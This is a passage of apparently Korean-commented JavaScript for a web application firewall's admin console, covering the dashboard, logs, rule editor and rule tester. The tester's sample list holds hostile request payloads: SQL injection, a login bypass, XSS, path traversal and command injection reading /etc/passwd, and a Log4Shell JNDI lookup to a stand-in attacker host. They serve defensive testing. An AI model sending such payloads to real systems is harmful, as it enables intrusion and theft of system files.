'use strict';
/* MyWAF 관리 콘솔
 * 보안 원칙: 이벤트에는 공격자가 보낸 문자열이 그대로 들어 있다.
 * 화면에 넣는 모든 값은 esc() 로 이스케이프한다 (콘솔 자체의 저장형 XSS 방지).
 * CSP 가 인라인 스크립트를 막으므로 onclick 속성 대신 addEventListener 만 쓴다. */

const $ = (s, el = document) => el.querySelector(s);
const $$ = (s, el = document) => [...el.querySelectorAll(s)];
const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const trunc = (s, n) => (s && s.length > n ? s.slice(0, n) + '…' : s || '');
const t = (ko, v) => I18N.t(ko, v);
const L = (map, k) => (map[k] ? t(map[k]) : k ?? ''); // 상수 표의 한국어 → 현재 언어
const loc = () => I18N.locale();
const fmtN = (n) => Number(n || 0).toLocaleString(loc());
const fmtDT = (x) => new Date(x).toLocaleString(loc(), { month: '2-digit', day: '2-digit', hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false });
const hhmm = (sec) => new Date(sec * 1000).toLocaleTimeString(loc(), { hour: '2-digit', minute: '2-digit', hour12: false });

const CAT = { sqli: 'SQL 인젝션', xss: 'XSS', lfi: '파일 접근(LFI)', rce: '명령 실행(RCE)', rfi: '원격 파일 포함', ssrf: 'SSRF', php: 'PHP 주입', upload: '파일 업로드', scanner: '스캐너', protocol: '프로토콜', custom: '사용자 정의', ipblock: 'IP 차단', ratelimit: '요청 수 제한' };
const MODE = { off: '끔@mode', detect: '탐지@mode', block: '차단@mode' };
const MODE_SUB = { off: '검사하지 않고 통과', detect: '기록만 하고 통과', block: '임계값 이상 차단' };
const RMODE = { inherit: '전체 따름', detect: '탐지만', block: '즉시 차단', off: '끔@mode' };
const SEV = { critical: '치명', high: '높음', medium: '보통', low: '낮음', info: '정보' };
const ACT = { blocked: '차단', detected: '탐지', pass: '통과' };
const SMODE = { inherit: '전체 따름', detect: '탐지@mode', block: '차단@mode', off: '검사 끔' };
const VIEWS = { dashboard: '대시보드', logs: '실시간 로그', sites: '보호 대상', rules: '룰 관리', tester: '룰 테스터', policy: '정책', settings: '설정 · 감사' };

const state = { meta: null, view: null, range: 60, site: '', sites: [], rules: [], policy: null, events: new Map(), es: null, dashTimer: null, dashPending: null, newCount: 0 };

/* ---------------- API ---------------- */
async function api(method, path, body) {
  const opt = { method, headers: { 'X-MyWAF': '1', 'X-MyWAF-Lang': I18N.lang }, credentials: 'same-origin' };
  if (body !== undefined) { opt.headers['Content-Type'] = 'application/json'; opt.body = JSON.stringify(body); }
  const r = await fetch(path, opt);
  let data = null;
  try { data = await r.json(); } catch { /* 본문 없음 */ }
  if (r.status === 401 && path !== '/api/login') { showScreen('login'); throw new Error((data && data.error) || t('로그인이 필요합니다')); }
  if (r.status === 403 && data && data.error === 'password_change_required') { showScreen('pwchange'); throw new Error(t('비밀번호를 먼저 바꿔야 합니다')); }
  if (!r.ok) throw new Error((data && data.error) || `HTTP ${r.status}`);
  return data;
}

function toast(msg, isErr) {
  const d = document.createElement('div');
  if (isErr) d.className = 'err';
  d.textContent = msg;
  $('#toast').appendChild(d);
  setTimeout(() => d.remove(), isErr ? 6000 : 3200);
}

/* ---------------- 화면 전환 ---------------- */
function showScreen(name) {
  for (const id of ['login', 'pwchange', 'app']) $('#' + id).classList.toggle('hidden', id !== name);
  if (name !== 'app' && state.es) { state.es.close(); state.es = null; }
  if (name === 'login') setTimeout(() => $('#lu').focus(), 0);
  if (name === 'pwchange') setTimeout(() => $('#pc').focus(), 0);
}

async function enterApp() {
  showScreen('app');
  state.meta = await api('GET', '/api/meta');
  state.policy = await api('GET', '/api/policy');
  state.rules = await api('GET', '/api/rules'); // 이벤트의 룰 이름을 현재 언어로 보여 주는 데 쓴다
  $('#ver').textContent = 'v' + state.meta.version;
  $('#userTxt').textContent = state.meta.user;
  state.sites = state.meta.sites;
  updateModeUI();
  fillSiteSelects();
  fillCatSelect($('#fCat'));
  fillCatSelect($('#rCat'), true);
  startStream();
  route();
}

function fillCatSelect(sel, rulesOnly) {
  const keys = rulesOnly ? state.meta.categories : [...state.meta.categories, 'ipblock', 'ratelimit'];
  const cur = sel.value;
  sel.length = 1;
  sel.options[0].text = t(rulesOnly ? '전체 유형' : '전체 유형');
  for (const k of keys) sel.add(new Option(L(CAT, k), k));
  sel.value = cur;
}

/* 룰 이름: 영어 화면이면 name_en (없으면 한국어 이름) */
const ruleName = (r) => (I18N.lang === 'en' && r.name_en ? r.name_en : r.name);
const ruleDesc = (r) => (I18N.lang === 'en' && r.description_en ? r.description_en : r.description || '');
/* 이벤트에 기록된 룰 이름(한국어)을 현재 언어로. 룰 ID 가 있으면 룰 목록에서, 없으면 고정 문구 표에서 찾는다 */
function matchName(id, name) {
  if (I18N.lang !== 'en') return name;
  if (id && id !== 'IP') {
    const r = state.rules.find((x) => x.id === Number(id));
    return r ? ruleName(r) : name;
  }
  const rl = /^요청 수 제한 초과 \((\d+)회\/(\d+)초\)$/.exec(name || '');
  if (rl) return t('요청 수 제한 초과 ({n}회/{w}초)', { n: rl[1], w: rl[2] });
  return ['IP 차단 목록', '요청 본문 크기 초과'].includes(name) ? t(name) : name;
}

/* 보호 대상 ID → 이름. 지워진 대상은 기록 당시 이름, 1.0 기록(빈 ID)은 기본 사이트 */
function siteName(id, recorded) {
  const k = id || 'default';
  const s = state.sites.find((x) => x.id === k);
  return s ? s.name : recorded || (k === 'default' ? t('기본 사이트') : k);
}

function fillSiteSelects() {
  for (const sel of [$('#dSite'), $('#fSite')]) {
    const cur = sel.value;
    sel.length = 1;
    sel.options[0].text = t('전체 보호 대상');
    for (const s of state.sites) sel.add(new Option(`${s.name} (:${s.port})`, s.id));
    sel.value = state.sites.some((s) => s.id === cur) ? cur : '';
  }
  if (!state.sites.some((s) => s.id === state.site)) state.site = $('#dSite').value = '';
}

function route() {
  const v = (location.hash || '#dashboard').slice(1);
  showView(VIEWS[v] ? v : 'dashboard');
}

function showView(v) {
  state.view = v;
  for (const k of Object.keys(VIEWS)) $('#v-' + k).classList.toggle('hidden', k !== v);
  $$('#nav a').forEach((a) => a.classList.toggle('on', a.dataset.view === v));
  $('#viewTitle').textContent = t(VIEWS[v]);
  clearInterval(state.dashTimer);
  if (v === 'logs') { state.newCount = 0; updateBadge(); }
  const loaders = { dashboard: loadDash, logs: loadLogs, sites: loadSites, rules: loadRules, policy: loadPolicy, settings: loadSettings, tester: async () => {} };
  loaders[v]().catch((e) => toast(e.message, true));
  if (v === 'dashboard') state.dashTimer = setInterval(() => loadDash().catch(() => {}), 10000);
}

function updateModeUI() {
  const m = state.policy.mode;
  const pill = $('#modePill');
  pill.className = 'pill ' + m;
  pill.textContent = t('모드: {m}', { m: L(MODE, m) });
  const on = state.sites.filter((x) => x.listening).length;
  $('#backendTxt').textContent = t('보호 대상 {n}개 · 수신 중 {m}개', { n: state.sites.length, m: on });
}

/* ---------------- 실시간 스트림 (SSE) ---------------- */
function startStream() {
  if (state.es) state.es.close();
  const es = new EventSource('/api/stream');
  es.onopen = () => setLive(true);
  es.onerror = () => setLive(false);
  es.onmessage = (m) => { try { onEvent(JSON.parse(m.data)); } catch { /* 무시 */ } };
  state.es = es;
}

function setLive(on) {
  state.live = on;
  $('#liveDot').classList.toggle('on', on);
  $('#liveTxt').textContent = on ? t('실시간 연결됨') : t('재연결 중…');
}

function onEvent(e) {
  state.events.set(e.id, e);
  $('#ticker').innerHTML = `${chip(e.action)} <b>${esc(L(CAT, e.category))}</b> · ${esc(siteName(e.site, e.site_name))} · ${esc(e.client_ip)} · <span class="mono">${esc(trunc(e.uri, 80))}</span>`;
  if (state.view === 'logs') {
    if ($('#fLive').checked && matchesFilter(e)) prependLog(e);
  } else {
    state.newCount++;
    updateBadge();
  }
  if (state.view === 'dashboard' && !state.dashPending) {
    state.dashPending = setTimeout(() => { state.dashPending = null; loadDash().catch(() => {}); }, 1500);
  }
}

function updateBadge() {
  const b = $('#newBadge');
  b.textContent = state.newCount > 99 ? '99+' : state.newCount;
  b.classList.toggle('hidden', state.newCount === 0);
}

/* ---------------- 공통 조각 ---------------- */
const chip = (a) => `<span class="chip ${esc(a)}">${esc(L(ACT, a))}</span>`;
const catTag = (c) => `<span class="tag">${esc(c ? L(CAT, c) : '-')}</span>`;
const sev = (s) => `<span class="sev ${esc(s)}">${esc(L(SEV, s))}</span>`;

function niceMax(v) {
  const p = Math.pow(10, Math.floor(Math.log10(v)));
  for (const m of [1, 2, 5, 10]) if (m * p >= v) return m * p;
  return 10 * p;
}

/* ---------------- 대시보드 ---------------- */
async function loadDash() {
  const qs = new URLSearchParams({ range: state.range });
  if (state.site) qs.set('site', state.site);
  const [s, pol, sites] = await Promise.all([api('GET', '/api/stats?' + qs), api('GET', '/api/policy'), api('GET', '/api/sites')]);
  state.policy = pol;
  state.sites = sites;
  fillSiteSelects();
  updateModeUI();
  $('#kTotal').textContent = fmtN(s.total);
  $('#kRate').textContent = t('분당 평균 {n}건', { n: fmtN(Math.round(s.total / s.range)) });
  $('#kDet').textContent = fmtN(s.detected);
  $('#kBlk').textContent = fmtN(s.blocked);
  $('#kRatio').textContent = s.total ? (((s.detected + s.blocked) / s.total) * 100).toFixed(1) + '%' : '0%';
  // 특정 보호 대상을 보고 있으면 그 대상에 실제로 적용되는 모드를 보여 준다
  const sel = state.sites.find((x) => x.id === state.site);
  const eff = sel && sel.mode !== 'inherit' ? sel.mode : pol.mode;
  const km = $('#kMode');
  km.className = 'kpi mode ' + eff;
  $('#kModeVal').textContent = L(MODE, eff);
  $('#kModeSub').textContent = (sel && sel.mode !== 'inherit' ? t('이 대상만 따로 지정 · ') : '') + t('{sub} · 임계 {n}점', { sub: L(MODE_SUB, eff), n: pol.threshold });
  drawSites(s);
  drawTimeline($('#chartTimeline'), s.timeline);
  drawCats($('#chartCats'), s.categories);
  drawTopIPs(s.top_ips, pol);
  $('#tRules').innerHTML = s.top_rules.length
    ? `<thead><tr><th>${t('룰')}</th><th>${t('이름')}</th><th class="num">${t('횟수')}</th><th class="num">${t('차단')}</th></tr></thead><tbody>` +
      s.top_rules.map((r) => `<tr class="clickable" data-rule="${esc(r.key)}"><td class="mono">${esc(r.key)}</td><td>${esc(matchName(r.key, r.label))}</td><td class="num">${fmtN(r.count)}</td><td class="num">${fmtN(r.blocked)}</td></tr>`).join('') + '</tbody>'
    : `<tbody><tr><td class="empty">${t('아직 탐지된 공격이 없습니다')}</td></tr></tbody>`;
  $('#tURIs').innerHTML = s.top_uris.length
    ? `<thead><tr><th>${t('경로')}</th><th class="num">${t('이벤트')}</th><th class="num">${t('차단')}</th></tr></thead><tbody>` +
      s.top_uris.map((u) => `<tr><td class="mono uri" title="${esc(u.key)}">${esc(u.key)}</td><td class="num">${fmtN(u.count)}</td><td class="num">${fmtN(u.blocked)}</td></tr>`).join('') + '</tbody>'
    : `<tbody><tr><td class="empty">${t('데이터 없음')}</td></tr></tbody>`;
  $('#dashUpdated').textContent = t('갱신 {t}', { t: new Date().toLocaleTimeString(loc(), { hour12: false }) });
}

function drawTimeline(el, pts) {
  const max = niceMax(Math.max(4, ...pts.map((p) => p.total)));
  const W = Math.max(el.clientWidth, 320), H = 240, pl = Math.max(46, 14 + fmtN(max).length * 7.5), pr = 10, pt = 10, pb = 26; // 왼쪽 여백은 눈금 글자 길이에 맞춤
  const iw = W - pl - pr, ih = H - pt - pb;
  const n = pts.length, bw = iw / n, gap = n > 60 ? 1 : 2;
  let s = `<svg width="${W}" height="${H}" viewBox="0 0 ${W} ${H}" role="img" aria-label="${t('시간대별 요청 막대 그래프')}">`;
  for (let i = 0; i <= 4; i++) {
    const y = pt + ih - (ih * i) / 4;
    s += `<line x1="${pl}" x2="${W - pr}" y1="${y}" y2="${y}" class="grid"/><text x="${pl - 8}" y="${y + 4}" class="ax" text-anchor="end">${fmtN((max * i) / 4)}</text>`;
  }
  pts.forEach((p, i) => {
    const x = pl + i * bw + gap / 2, w = Math.max(1, bw - gap);
    const clean = Math.max(0, p.total - p.detected - p.blocked);
    let y = pt + ih;
    for (const [v, cls] of [[p.blocked, 'b-block'], [p.detected, 'b-watch'], [clean, 'b-pass']]) {
      if (v <= 0) continue;
      const h = (ih * v) / max;
      y -= h;
      s += `<rect x="${x.toFixed(1)}" y="${y.toFixed(1)}" width="${w.toFixed(1)}" height="${h.toFixed(1)}" class="${cls}"><title>${t('{t} · 전체 {a} · 탐지 {d} · 차단 {b}', { t: hhmm(p.t), a: fmtN(p.total), d: fmtN(p.detected), b: fmtN(p.blocked) })}</title></rect>`;
    }
  });
  const every = Math.ceil(n / 7);
  pts.forEach((p, i) => { if (i % every === 0) s += `<text x="${(pl + i * bw + bw / 2).toFixed(1)}" y="${H - 7}" class="ax" text-anchor="middle">${hhmm(p.t)}</text>`; });
  el.innerHTML = s + '</svg>';
}

function drawSites(s) {
  const tr = I18N.t; // 아래에서 t 는 집계 항목 변수로 쓰인다
  const tally = s.sites || [];
  const by = Object.fromEntries(tally.map((t) => [t.key, t]));
  const rows = state.sites.map((x) => ({ x, t: by[x.id] || { total: 0, detected: 0, blocked: 0 } }));
  // 지워진 보호 대상의 기록도 기간 안에 있으면 보여 준다
  for (const t of tally) if (!state.sites.some((x) => x.id === t.key)) rows.push({ x: { id: t.key, name: tr('{name} (삭제됨)', { name: t.name || t.key }), port: '-', backend: '' }, t });
  // 1.1 이전 집계에는 보호 대상 구분이 없다 — 합계가 맞도록 따로 한 줄
  if (!state.site) {
    const sum = (k) => tally.reduce((a, t) => a + t[k], 0);
    const rest = { total: s.total - sum('total'), detected: s.detected - sum('detected'), blocked: s.blocked - sum('blocked') };
    if (rest.total > 0) rows.push({ x: { id: '', name: tr('구분 없음 (1.1 이전 기록)'), port: '-', backend: '', nofilter: true }, t: rest });
  }
  $('#tSites').innerHTML = rows.length
    ? `<thead><tr><th>${tr('보호 대상@one')}</th><th>${tr('WAF 포트')}</th><th>${tr('실제 서버')}</th><th class="num">${tr('요청')}</th><th class="num">${tr('탐지')}</th><th class="num">${tr('차단')}</th><th class="num">${tr('공격 비율')}</th></tr></thead><tbody>` +
      rows.map(({ x, t }) => `<tr ${x.nofilter ? 'class="muted"' : `class="clickable ${x.id === state.site ? 'sel' : ''}" data-sitefilter="${esc(x.id)}"`}><td><b>${esc(x.name)}</b></td><td class="mono">${esc(x.port)}</td><td class="mono small">${esc(x.backend)}</td><td class="num">${fmtN(t.total)}</td><td class="num">${fmtN(t.detected)}</td><td class="num">${fmtN(t.blocked)}</td><td class="num">${t.total ? (((t.detected + t.blocked) / t.total) * 100).toFixed(1) + '%' : '-'}</td></tr>`).join('') + '</tbody>'
    : `<tbody><tr><td class="empty">${tr('등록된 보호 대상이 없습니다')}</td></tr></tbody>`;
}

function drawCats(el, cats) {
  if (!cats.length) { el.innerHTML = `<div class="empty">${t('아직 탐지된 공격이 없습니다')}</div>`; return; }
  const max = Math.max(...cats.map((c) => c.count));
  el.innerHTML = '<div class="hbars">' + cats.map((c) => {
    const wb = (c.blocked / max) * 100, ww = ((c.count - c.blocked) / max) * 100;
    return `<div class="hbar"><span>${esc(L(CAT, c.key))}</span><div class="track"><div class="fill-b" style="width:${wb}%"></div><div class="fill-w" style="width:${ww}%"></div></div><span class="n">${fmtN(c.count)} (${fmtN(c.blocked)})</span></div>`;
  }).join('') + '</div>';
}

function drawTopIPs(ips, pol) {
  const blocked = new Set(pol.block_ips);
  $('#tIPs').innerHTML = ips.length
    ? `<thead><tr><th>IP</th><th class="num">${t('이벤트')}</th><th class="num">${t('차단')}</th><th></th></tr></thead><tbody>` +
      ips.map((r) => `<tr><td class="mono"><a href="#logs" data-ipfilter="${esc(r.key)}">${esc(r.key)}</a></td><td class="num">${fmtN(r.count)}</td><td class="num">${fmtN(r.blocked)}</td><td class="num">${
        blocked.has(r.key) ? `<button class="btn sm ghost" data-unblock="${esc(r.key)}">${t('차단 해제')}</button>` : `<button class="btn sm danger" data-block="${esc(r.key)}">${t('IP 차단')}</button>`}</td></tr>`).join('') + '</tbody>'
    : `<tbody><tr><td class="empty">${t('데이터 없음')}</td></tr></tbody>`;
}

async function ipAction(ip, action) {
  if (action === 'add' && !confirm(t('{ip} 를 차단 목록에 추가할까요?\n이 IP의 모든 요청이 모드와 무관하게 403으로 차단됩니다.', { ip }))) return;
  state.policy = await api('POST', '/api/ipblock', { ip, action });
  toast(action === 'add' ? t('{ip} 차단됨', { ip }) : t('{ip} 차단 해제됨', { ip }));
  if (state.view === 'dashboard') loadDash();
}

/* ---------------- 실시간 로그 ---------------- */
function currentFilter() {
  const q = $('#fQ').value.trim();
  const m = q.match(/^rule:(\d+)$/i);
  return { site: $('#fSite').value, action: $('#fAction').value, category: $('#fCat').value, ip: $('#fIP').value.trim(), q: m ? '' : q, rule: m ? m[1] : '' };
}

function matchesFilter(e) {
  const f = currentFilter();
  if (f.site && (e.site || 'default') !== f.site) return false;
  if (f.action && e.action !== f.action) return false;
  if (f.category && e.category !== f.category) return false;
  if (f.ip && e.client_ip !== f.ip) return false;
  if (f.rule && !e.matches.some((m) => String(m.rule_id) === f.rule)) return false;
  if (f.q) {
    const q = f.q.toLowerCase();
    const hay = (e.uri + ' ' + e.ua + ' ' + e.client_ip + ' ' + e.matches.map((m) => m.name + ' ' + matchName(m.rule_id, m.name) + ' ' + m.value).join(' ')).toLowerCase();
    if (!hay.includes(q)) return false;
  }
  return true;
}

async function loadLogs() {
  const f = currentFilter();
  const qs = new URLSearchParams({ limit: 300 });
  for (const [k, v] of Object.entries(f)) if (v) qs.set(k, v);
  const list = await api('GET', '/api/events?' + qs);
  for (const e of list) state.events.set(e.id, e);
  const tb = $('#tLogs tbody');
  tb.innerHTML = list.length ? list.map(logRow).join('') : `<tr><td colspan="9" class="empty">${t('조건에 맞는 이벤트가 없습니다')}</td></tr>`;
  $('#logCount').textContent = t('{n}건 표시 (최신순, 최대 300건)', { n: fmtN(list.length) });
}

function logRow(e) {
  return `<tr data-id="${esc(e.id)}"><td class="mono nowrap">${esc(fmtDT(e.time))}</td><td>${chip(e.action)}</td><td class="nowrap">${esc(siteName(e.site, e.site_name))}</td><td class="mono">${esc(e.client_ip)}</td><td class="mono">${esc(e.method)}</td><td class="mono uri" title="${esc(e.uri)}">${esc(e.uri)}</td><td>${catTag(e.category)}</td><td class="num mono">${e.score}</td><td class="num mono">${e.status || '-'}</td></tr>`;
}

function prependLog(e) {
  const tb = $('#tLogs tbody');
  if (tb.querySelector('.empty')) tb.innerHTML = '';
  tb.insertAdjacentHTML('afterbegin', logRow(e));
  tb.firstElementChild.classList.add('flash');
  while (tb.children.length > 300) tb.lastElementChild.remove();
}

function openEvent(id) {
  const e = state.events.get(id);
  if (!e) return;
  const blocked = (state.policy.block_ips || []).includes(e.client_ip);
  $('#dTitle').innerHTML = `${chip(e.action)} ${t('이벤트 상세')} <span class="mono muted small">${esc(e.id)}</span>`;
  $('#dBody').innerHTML = `
    <dl class="kv">
      <dt>${t('시간')}</dt><dd class="mono">${esc(new Date(e.time).toLocaleString(loc(), { hour12: false }))}</dd>
      <dt>${t('보호 대상@one')}</dt><dd>${esc(siteName(e.site, e.site_name))}</dd>
      <dt>${t('출발 IP')}</dt><dd class="mono">${esc(e.client_ip)} ${blocked ? `<span class="tag">${t('차단 목록에 있음')}</span>` : ''}</dd>
      <dt>${t('요청@one')}</dt><dd class="mono">${esc(e.method)} ${esc(e.host)}${esc(e.uri)}</dd>
      <dt>User-Agent</dt><dd class="mono">${esc(e.ua) || `<span class="muted">${t('(없음)')}</span>`}</dd>
      <dt>${t('판정')}</dt><dd>${chip(e.action)} ${t('응답')} <b class="mono">${e.status || '-'}</b> · ${t('적용 모드')} ${esc(L(MODE, e.mode))}</dd>
      <dt>${t('점수')}</dt><dd>${t('{s}점 (임계 {t}점)', { s: `<b class="mono">${e.score}</b>`, t: state.policy.threshold })} · ${t('대표 유형')} ${catTag(e.category)}</dd>
    </dl>
    <div class="sec-t">${t('걸린 룰 {n}개', { n: e.matches.length })}</div>
    <table class="tbl"><thead><tr><th>${t('룰')}</th><th>${t('이름')}</th><th>${t('검사 위치')}</th><th>${t('탐지 문자열')}</th><th class="num">${t('점수')}</th><th>${t('반영')}</th></tr></thead><tbody>
    ${e.matches.map((m) => `<tr><td class="mono">${m.rule_id || '-'}</td><td>${esc(matchName(m.rule_id, m.name))} ${sev(m.severity)}</td><td class="mono small">${esc(m.target)}</td><td class="mono small">${esc(m.value)}</td><td class="num mono">${m.score}</td><td class="small">${esc(m.mode === 'block' ? t('차단 점수에 합산') : m.mode === 'detect' ? t('기록만') : m.mode)}</td></tr>`).join('')}
    </tbody></table>
    ${e.body ? `<div class="sec-t">${t('요청 본문 (앞 1KB)')}</div><pre class="box">${esc(e.body)}</pre>` : ''}
    <div class="actions" style="margin-top:18px">
      ${blocked ? `<button class="btn" data-unblock="${esc(e.client_ip)}">${t('IP 차단 해제')}</button>` : `<button class="btn danger" data-block="${esc(e.client_ip)}">${t('이 IP 차단')}</button>`}
      <button class="btn ghost" data-ipfilter="${esc(e.client_ip)}">${t('이 IP 이벤트만 보기')}</button>
      ${e.matches[0] && e.matches[0].rule_id ? `<button class="btn ghost" data-editrule="${e.matches[0].rule_id}">${t('룰 {id} 편집', { id: e.matches[0].rule_id })}</button>` : ''}
    </div>`;
  $('#drawer').classList.remove('hidden');
}

/* ---------------- 룰 관리 ---------------- */
async function loadRules() {
  state.rules = await api('GET', '/api/rules');
  renderRules();
}

function renderRules() {
  const q = $('#rQ').value.trim().toLowerCase(), cat = $('#rCat').value, st = $('#rState').value;
  const list = state.rules.filter((r) =>
    (!cat || r.category === cat) &&
    (!st || (st === 'on') === (r.enabled && r.mode !== 'off')) &&
    (!q || `${r.id} ${r.name} ${r.name_en || ''} ${r.pattern} ${r.description || ''} ${r.description_en || ''}`.toLowerCase().includes(q)));
  const on = state.rules.filter((r) => r.enabled && r.mode !== 'off').length;
  $('#rCount').textContent = t('{n}개 표시 · 전체 {t}개 중 {o}개 사용', { n: list.length, t: state.rules.length, o: on });
  $('#tRuleList tbody').innerHTML = list.map((r) => `
    <tr class="${r.enabled ? '' : 'off'}" data-id="${r.id}">
      <td><label class="switch" title="${t('사용/중지')}"><input type="checkbox" data-act="toggle" ${r.enabled ? 'checked' : ''} aria-label="${t('룰 {id} 사용', { id: r.id })}"><span></span></label></td>
      <td class="mono">${r.id}</td>
      <td>${esc(ruleName(r))}${ruleDesc(r) ? `<div class="muted small">${esc(ruleDesc(r))}</div>` : ''}</td>
      <td>${catTag(r.category)}</td>
      <td class="mono small">${esc(r.targets.join(', '))}</td>
      <td class="num mono">${r.score}</td>
      <td>${sev(r.severity)}</td>
      <td><select data-act="mode" aria-label="${t('룰 {id} 모드', { id: r.id })}">${Object.entries(RMODE).map(([k, v]) => `<option value="${k}" ${k === r.mode ? 'selected' : ''}>${t(v)}</option>`).join('')}</select></td>
      <td class="nowrap"><button class="btn sm ghost" data-act="edit">${t('편집')}</button> <button class="btn sm danger" data-act="del">${t('삭제')}</button></td>
    </tr>`).join('') || `<tr><td colspan="9" class="empty">${t('조건에 맞는 룰이 없습니다')}</td></tr>`;
}

async function saveRule(r, isNew) {
  const out = isNew ? await api('POST', '/api/rules', r) : await api('PUT', '/api/rules/' + r.id, r);
  await loadRules();
  return out;
}

function ruleField(id, label, html, cls = '') { return `<div class="${cls}"><label for="${id}">${label}</label>${html}</div>`; }

function openRuleEditor(rule) {
  const isNew = !rule;
  const r = rule || { id: 0, name: '', category: 'custom', targets: ['ARGS'], transforms: ['urldecode', 'lowercase'], operator: 'regex', pattern: '', score: 5, severity: 'high', mode: 'inherit', enabled: true, description: '', name_en: '', description_en: '' };
  const M = state.meta;
  const opts = (list, cur, labels) => list.map((k) => `<option value="${esc(k)}" ${k === cur ? 'selected' : ''}>${esc(labels ? L(labels, k) : k)}</option>`).join('');
  const checks = (name, list, cur) => `<div class="checks">${list.map((k) => `<label><input type="checkbox" name="${name}" value="${esc(k)}" ${cur.includes(k) ? 'checked' : ''}>${esc(k)}</label>`).join('')}</div>`;
  $('#mTitle').textContent = isNew ? t('새 룰 만들기') : t('룰 {id} 편집', { id: r.id });
  $('#mErr').textContent = '';
  $('#mBody').innerHTML = `<div class="form-grid">
    ${ruleField('eId', 'ID', `<input id="eId" type="number" value="${r.id || ''}" ${isNew ? `placeholder="${t('비우면 109001부터 자동')}"` : 'readonly'}>`)}
    ${ruleField('eName', t('이름'), `<input id="eName" value="${esc(r.name)}" required>`, 's2')}
    ${ruleField('eEnabled', t('사용'), `<select id="eEnabled"><option value="1" ${r.enabled ? 'selected' : ''}>${t('사용')}</option><option value="0" ${r.enabled ? '' : 'selected'}>${t('중지')}</option></select>`)}
    ${ruleField('eNameEn', t('영어 이름 (선택)'), `<input id="eNameEn" value="${esc(r.name_en || '')}" maxlength="200">`, 's4')}
    ${ruleField('eCat', t('유형'), `<select id="eCat">${opts(M.categories, r.category, CAT)}</select>`)}
    ${ruleField('eSev', t('심각도'), `<select id="eSev">${opts(M.severities, r.severity, SEV)}</select>`)}
    ${ruleField('eScore', t('점수 (0~100)'), `<input id="eScore" type="number" min="0" max="100" value="${r.score}">`)}
    ${ruleField('eMode', t('룰 모드'), `<select id="eMode">${opts(M.modes, r.mode, RMODE)}</select>`)}
    <div class="s4"><label>${t('검사 대상')}</label>${checks('target', M.targets, r.targets)}</div>
    <div class="s4"><label>${t('변환 (위에서부터 순서대로 적용)')}</label>${checks('tf', M.transforms, r.transforms)}</div>
    ${ruleField('eOp', t('연산자'), `<select id="eOp">${opts(M.operators, r.operator)}</select>`)}
    ${ruleField('ePat', t('패턴'), `<textarea id="ePat" rows="3" class="mono">${esc(r.pattern)}</textarea>`, 's4')}
    <p class="muted small s4">${t('regex: Go RE2 정규식 · contains: 부분 문자열 · pm: 공백으로 구분한 단어 중 하나 포함 · notpm: 목록에 없으면 걸림 · length_gt: 길이가 숫자보다 크면 · eq: 정확히 일치')}</p>
    ${ruleField('eDesc', t('설명'), `<input id="eDesc" value="${esc(r.description || '')}" maxlength="500">`, 's4')}
    ${ruleField('eDescEn', t('영어 설명 (선택)'), `<input id="eDescEn" value="${esc(r.description_en || '')}" maxlength="500">`, 's4')}
  </div>`;
  $('#ruleForm').onsubmit = async (ev) => {
    ev.preventDefault();
    const nr = {
      id: Number($('#eId').value) || 0, name: $('#eName').value, category: $('#eCat').value, severity: $('#eSev').value,
      score: Number($('#eScore').value), mode: $('#eMode').value, enabled: $('#eEnabled').value === '1',
      targets: $$('input[name=target]:checked').map((x) => x.value), operator: $('#eOp').value,
      transforms: M.transforms.filter((t) => $(`input[name=tf][value="${t}"]`).checked),
      pattern: $('#ePat').value, description: $('#eDesc').value,
      name_en: $('#eNameEn').value, description_en: $('#eDescEn').value,
    };
    try {
      const saved = await saveRule(nr, isNew);
      $('#modal').classList.add('hidden');
      toast(t('룰 {id} 저장 — 즉시 적용됨', { id: saved.id }));
    } catch (e) { $('#mErr').textContent = e.message; }
  };
  $('#modal').classList.remove('hidden');
  setTimeout(() => $('#eName').focus(), 0);
}

/* ---------------- 룰 테스터 ---------------- */
const SAMPLES = {
  '정상 요청': { m: 'GET', u: '/product.php?id=3', h: 'User-Agent: Mozilla/5.0', b: '' },
  'SQLi UNION': { m: 'GET', u: '/product.php?id=0+union+select+1,2,3--+-', h: 'User-Agent: Mozilla/5.0', b: '' },
  '로그인 우회': { m: 'POST', u: '/login.php', h: 'User-Agent: Mozilla/5.0\nContent-Type: application/x-www-form-urlencoded', b: "username=admin'+or+'1'%3D'1&password=x" },
  'XSS': { m: 'GET', u: '/search.php?q=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E', h: 'User-Agent: Mozilla/5.0', b: '' },
  '경로 이동': { m: 'GET', u: '/product.php?file=..%252f..%252fetc%252fpasswd', h: 'User-Agent: Mozilla/5.0', b: '' },
  '명령 실행': { m: 'GET', u: '/search.php?q=%3Bcat+/etc/passwd', h: 'User-Agent: Mozilla/5.0', b: '' },
  'Log4Shell': { m: 'GET', u: '/', h: 'User-Agent: Mozilla/5.0\nX-Api-Version: ${jndi:ldap://attacker/a}', b: '' },
  '스캐너': { m: 'GET', u: '/', h: 'User-Agent: sqlmap/1.8#stable', b: '' },
  '문장 검색(오탐 확인)': { m: 'GET', u: '/search.php?q=please+select+a+color+from+the+list', h: 'User-Agent: Mozilla/5.0', b: '' },
};

function renderSamples() {
  $('#samples').innerHTML = Object.keys(SAMPLES).map((k) => `<button class="btn sm" data-sample="${esc(k)}">${esc(t(k))}</button>`).join('');
}

async function runTest() {
  const body = { method: $('#tMethod').value, uri: $('#tURI').value.trim().replace(/ /g, '%20'), headers: $('#tHeaders').value, body: $('#tBody').value };
  const res = await api('POST', '/api/rules/test', body);
  const cur = res.current, thr = res.threshold;
  const say = { blocked: t('차단 — 403 응답'), detected: t('탐지 — 통과하지만 기록'), pass: t('통과 — 걸린 룰 없음') };
  const pct = Math.min(100, (cur.score / Math.max(thr * 2, cur.score, 1)) * 100);
  const thrPct = (thr / Math.max(thr * 2, cur.score, 1)) * 100;
  $('#tResult').className = '';
  $('#tResult').innerHTML = `
    <div class="verdict ${cur.action}">
      <div class="muted small">${t('현재 정책 ({m} 모드)에서', { m: esc(L(MODE, res.current_mode)) })}</div>
      <div class="big">${esc(say[cur.action])}</div>
      <div class="scorebar"><div class="f ${cur.score >= thr ? 'over' : ''}" style="width:${pct}%"></div><div class="thr" style="left:${thrPct}%" title="${t('임계값')}"></div></div>
